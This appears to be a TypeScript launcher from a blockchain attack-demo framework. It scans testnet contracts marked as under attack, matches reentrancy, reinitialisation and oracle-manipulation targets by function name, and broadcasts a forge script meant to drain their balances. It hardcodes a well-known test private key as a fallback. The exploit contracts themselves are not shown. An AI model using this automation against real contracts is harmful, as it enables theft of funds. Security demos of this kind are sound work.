#!/usr/bin/env tsx
/**
 * execute-attacks.ts
 *
 * Reads live scan results, identifies vulnerable contracts by function signature,
 * and runs the ExecuteAttacks forge script against the appropriate targets.
 *
 * Usage:
 *   npm run demo:attack
 *   # or directly:
 *   RPC_URL=http://localhost:8545 tsx scripts/execute-attacks.ts
 */

import { execSync } from "node:child_process"
import { dirname, join } from "node:path"
import { fileURLToPath } from "node:url"
import { existsSync, readFileSync } from "node:fs"
import { client } from "../src/client.js"
import { runScan } from "../src/scanner/runScan.js"
import type { ContractInfo } from "../src/detectors/types.js"

const __dirname = dirname(fileURLToPath(import.meta.url))
const ROOT = join(__dirname, "../..")  // battlechain-bot-framework/

function loadEnv() {
  const envPath = join(__dirname, "../../../.env")
  if (!existsSync(envPath)) return
  for (const line of readFileSync(envPath, "utf8").split("\n")) {
    const m = line.match(/^\s*([^#=\s][^=]*)=(.*)$/)
    if (m) process.env[m[1].trim()] ??= m[2].trim().replace(/^["']|["']$/g, "")
  }
}
loadEnv()

const RPC_URL = process.env.RPC_URL ?? "https://testnet.battlechain.com:3051"
const ANVIL_KEY = "0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"

// ─── Vulnerability → target address matching ──────────────────────────────────
// Identify which contract is which by inspecting the matched function signatures.

function matchBank(contract: ContractInfo): boolean {
  return contract.detections.some(
    (d) =>
      d.vulnerable &&
      d.matchedFunctions.some((f) => /withdraw/i.test(f)),
  )
}

function matchVault(contract: ContractInfo): boolean {
  return contract.detections.some(
    (d) =>
      d.vulnerable &&
      d.matchedFunctions.some((f) => /initialize/i.test(f)),
  )
}

function matchLending(contract: ContractInfo): boolean {
  return contract.detections.some(
    (d) =>
      d.vulnerable &&
      d.matchedFunctions.some((f) => /setPrice|price/i.test(f)),
  )
}

// ─── Main ─────────────────────────────────────────────────────────────────────
async function main() {
  console.log(`\n  Attack Bot`)
  console.log(`  RPC: ${RPC_URL}\n`)

  console.log(`  Scanning for vulnerable targets... (RPC: ${RPC_URL})`)
  const SCAN_TIMEOUT_MS = 60_000
  const results = await Promise.race([
    runScan(client),
    new Promise<never>((_, reject) =>
      setTimeout(() => reject(new Error(`runScan timed out after ${SCAN_TIMEOUT_MS / 1000}s — RPC may be returning 502s`)), SCAN_TIMEOUT_MS)
    ),
  ])

  if (results.length === 0) {
    console.log("  No UNDER_ATTACK targets found. Run demo:activate first.\n")
    process.exit(0)
  }

  let bankAddress = ""
  let vaultAddress = ""
  let lendingAddress = ""

  for (const result of results) {
    console.log(`  Agreement: ${result.agreementAddress}  (${result.contracts.length} contracts)`)

    for (const contract of result.contracts) {
      const vulns = contract.detections.filter((d) => d.vulnerable)
      if (vulns.length === 0) continue

      const ethEther = Number(contract.ethBalance) / 1e18
      console.log(
        `    Contract ${contract.address}  Ξ${ethEther.toFixed(3)}  ` +
          vulns.map((d) => d.description).join(", "),
      )

      if (!bankAddress && matchBank(contract)) {
        bankAddress = contract.address
        console.log("      → matched AttackBank (reentrancy)")
      } else if (!vaultAddress && matchVault(contract)) {
        vaultAddress = contract.address
        console.log("      → matched AttackVault (reinitialize)")
      } else if (!lendingAddress && matchLending(contract)) {
        lendingAddress = contract.address
        console.log("      → matched AttackLending (oracle manipulation)")
      }
    }
  }

  if (!bankAddress && !vaultAddress && !lendingAddress) {
    console.log("\n  No recognized vulnerable contracts found in scan results.\n")
    process.exit(1)
  }

  console.log("\n  Targets resolved:")
  if (bankAddress)    console.log(`    Bank:    ${bankAddress}`)
  if (vaultAddress)   console.log(`    Vault:   ${vaultAddress}`)
  if (lendingAddress) console.log(`    Lending: ${lendingAddress}`)

  // ─── Run forge script ───────────────────────────────────────────────────────
  const env: NodeJS.ProcessEnv = {
    ...process.env,
    BANK_ADDRESS:    bankAddress,
    VAULT_ADDRESS:   vaultAddress,
    LENDING_ADDRESS: lendingAddress,
  }

  const privateKey = process.env.PRIVATE_KEY ?? process.env.BOT_KEY ?? ANVIL_KEY
  const isLocal = RPC_URL.includes("localhost") || RPC_URL.includes("127.0.0.1")

  // Fetch live gas price and double it for reliable inclusion on testnet
  let gasPrice = ""
  if (!isLocal) {
    const gasPriceCmd = `cast gas-price --rpc-url ${RPC_URL}`
    console.log(`  Running: ${gasPriceCmd}`)
    try {
      const { execSync: exec } = await import("node:child_process")
      const raw = exec(gasPriceCmd, { encoding: "utf8", timeout: 15_000 }).trim()
      gasPrice = String(BigInt(raw) * 10n)
      console.log(`  Gas price: ${gasPrice} wei`)
    } catch (e) {
      const msg = e instanceof Error ? e.message.split("\n")[0] : String(e)
      console.warn(`  [WARN] cast gas-price failed (${msg}) — forge will use its default`)
    }
  }

  const cmd = [
    "forge script script/ExecuteAttacks.s.sol",
    `--rpc-url ${RPC_URL}`,
    `--private-key ${privateKey}`,
    "--broadcast",
    gasPrice ? `--gas-price ${gasPrice}` : "",
    "--legacy",
    isLocal ? "" : "--skip-simulation",
  ].filter(Boolean).join(" ")

  console.log(`\n  Running: ${cmd}\n`)

  try {
    execSync(cmd, { cwd: ROOT, env, stdio: "inherit" })
    console.log("\n  Done! Check the browser — balances should drop to 0.\n")
  } catch (e) {
    console.error("\n  Forge script failed. Check output above for details.\n")
    process.exit(1)
  }
}

main().catch((e) => {
  console.error(e)
  process.exit(1)
})
